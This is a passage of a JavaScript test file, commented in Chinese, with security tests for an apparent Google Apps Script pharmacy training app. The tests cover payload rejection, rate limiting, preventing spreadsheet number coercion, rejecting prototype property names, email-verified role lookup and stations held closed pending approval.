  const gas = isles(), u = user(gas, 'u1'), K = gas.ctx.PQIsles, old = { sim_sha: '0'.repeat(12) }, good = plain(K.ST[S].best(1, {})), junk = (log) => code(u.run(S, 1, log, old));
  assert.equal(junk([['x', 'A123' + '456789']]), 'ERR_PAYLOAD'); assert.equal(junk([[good[0][0], 'wang-xiao-ming']]), 'ERR_PAYLOAD'); assert.equal(rowsOf(gas, '關卡紀錄').length, 0);
  for (let i = 0; i < 5; i++) assert.equal(code(u.run(S, i, null, old)), 'OK'); assert.equal(code(u.run('E2-PC1', 1, null, old)), 'ERR_RAW_CAP'); assert.equal(code(u.run(S, 9)), 'OK', '新版的照收'); assert.equal(u('getIsles').data.used_today, 6);
  K.ORDER.forEach((id) => { const ops = gas.ctx.PQ_ISLE_OPS[id]; for (let s = 40; s < 46; s++) [K.ST[id].best(s, {}), ...K.ST[id].bad(s, {})].forEach((l) => assert.ok(gas.ctx.pqRawOk_(id, plain(l)), id + ' ' + ops)); });
});

T('SEC-18 重算一直失敗：每人每小時 30 次後先停，不再花力氣重算；別人不受影響', () => {
  const gas = isles(), u = user(gas, 'u1'), K = gas.ctx.PQIsles; for (let i = 0; i < 30; i++) assert.equal(code(u.run(S, i, [['go'], ['go']])), 'ERR_REPLAY');
  const rp = K.replay; let n = 0; K.replay = (...a) => { n++; return rp(...a); }; assert.equal(code(u.run(S, 1)), 'ERR_RATE_LIMITED'); assert.equal(n, 0); assert.equal(code(user(gas, 'u2').run(S, 1)), 'OK');
});

T('SEC-19 指紋、日期、號碼不會被試算表改成數字：1234e5、00012345 原樣存、原樣比對', () => {
  const gas = isles(), C = gas.ctx, u = user(gas, 'u1'), a = user(gas, 'ta', '教師'), b = user(gas, 'tb', '教師'), id = 'E2-PC1', K = C.PQIsles; Object.keys(C.PQ_ISLES_SHEETS).forEach((n) => { const s = gas.ss.getSheetByName(n); s.coerce = true; s.strictRows = true; });
  ['關卡紀錄', '關卡摘要', '關卡'].forEach((n) => { gas.ss.getSheetByName(n).fmt.length = 0; });   // 就算有人把整張的格式改回自動，寫入的那一列仍是純文字
  const e = '123456789e12'.slice(0, 12), keep = K.SHA[S]; K.SHA[S] = e; const k = { idempotency_key: '00012345' }, r = u.run(S, 1, null, k); assert.equal(r.ok, true); assert.equal(cell(gas, '關卡紀錄', 0, 'sim_sha'), e); assert.equal(cell(gas, '關卡紀錄', 0, 'idempotency_key'), '00012345'); assert.equal(u.run(S, 1, null, k).data.duplicate, true); K.SHA[S] = keep;
  K.SHA[id] = e; C.PQ_PACK_VIEW_SHA[id] = '000000000123'; a.sign(id, '同意', '藥師甲'); assert.equal(b.sign(id, '同意', '藥師乙').data.state, '兩位都同意');
  const t = gas.ss.getSheetByName('帶回工作'); t.set(3, 1, '1234e5'); assert.equal(typeof t.data[2][0], 'string', '新分頁整張是純文字'); t.fmt.length = 0; t.set(3, 1, '1234e5'); assert.equal(t.data[2][0], 123400000, '模擬的自動轉型真的有作用');
  // 超過原本的 1000 列時會先加列
  const sh = gas.ss.getSheetByName('關卡紀錄'); while (sh.data.length < 1000) sh.data.push(sh.data[1].map((x, i) => (i === 1 ? 'p1_z' : i === 15 ? 'z' : x))); assert.equal(code(u.run(S, 7)), 'OK'); assert.ok(sh.getMaxRows() > 1000);
});

T('SEC-20 物件本來就有的名字（toString、valueOf、constructor…）不收，當動作名或參數都一樣', () => {
  const gas = isles(), u = user(gas, 'u1'); Object.getOwnPropertyNames(Object.prototype).concat('prototype').forEach((x) => { assert.equal(code(u.run(S, 1, [['see', x], ['go']])), 'ERR_PAYLOAD', x); assert.equal(code(u.run(S, 1, [[x]])), 'ERR_PAYLOAD', x); });
  assert.equal(code(u('setIsleTask', { station: 'toString', state: '試試' })), 'ERR_NOT_FOUND'); assert.equal(rowsOf(gas, '關卡紀錄').length, 0);
});

T('SEC-21 三段鎖與名單小工具：名單第一個符合的有效列為準；沒有驗證過的信箱不算', () => {
  const gas = base(), C = gas.ctx, now = Date.now(), cl = (email, v) => ({ email, email_verified: v === undefined ? true : v }); list(gas, 'A@Example.com', '機構管理者'); list(gas, 'b@example.com', '學員'); list(gas, 'c@example.com', '教師', { '生效日': '2099-01-01' });
  assert.equal(C.pqAuthListRole_(cl('a@example.com'), now), '管理者'); assert.equal(C.pqAuthListRole_(cl('a@example.com', false), now), null); assert.equal(C.pqSignerOf_(cl('b@example.com'), now, 'k'), ''); assert.equal(C.pqAuthListRole_(cl('c@example.com'), now), null); assert.match(C.pqSignerOf_(cl('a@example.com'), now, 'k'), /^sg_/); assert.equal(C.pqAuthListRole_(cl(''), now), null);
});

T('SEC-22 等院內核定的站：建立時就是關的，選單 15 不會一起打開並列出站名；單站改 TRUE 才開；其他關著的站照樣打開', () => {
  const gas = isles(), C = gas.ctx, held = C.PQIsles.ORDER.filter((id) => C.pqIslesHeld_(id)); assert.deepEqual([...held].sort(), ['E2-PK', 'E8-PK', 'E8-SBP2']);
  gas.ss.getSheetByName('關卡').data.splice(1); C.pqIslesSetup_(true); const O = colOf(gas, '關卡', '開放(TRUE/FALSE)');
  assert.deepEqual(rowsOf(gas, '關卡').filter((r) => String(r[O]) !== 'TRUE').map((r) => r[0]).sort(), ['E2-PK', 'E8-PK', 'E8-SBP2']);
  setCell(gas, 'E2-PC5', '開放(TRUE/FALSE)', 'FALSE'); const said = ui(gas, 'OK'); C.pqMenuIslesOn(); assert.ok(said[0].includes('E2-PC5') && said[0].includes('等院內核定') && said[0].includes('E8-PK'));
  assert.equal(rowsOf(gas, '關卡').filter((r) => String(r[O]) === 'TRUE').length, 52);
  const u = user(gas, 'u1'); assert.equal(code(u.run('E8-PK', 1)), 'ERR_STATION_CLOSED'); assert.ok(JSON.stringify(u('getIsles').data).includes('等院內核定後開放'));
  setCell(gas, 'E8-PK', '開放(TRUE/FALSE)', 'TRUE'); assert.equal(code(u.run('E8-PK', 1)), 'OK');
});
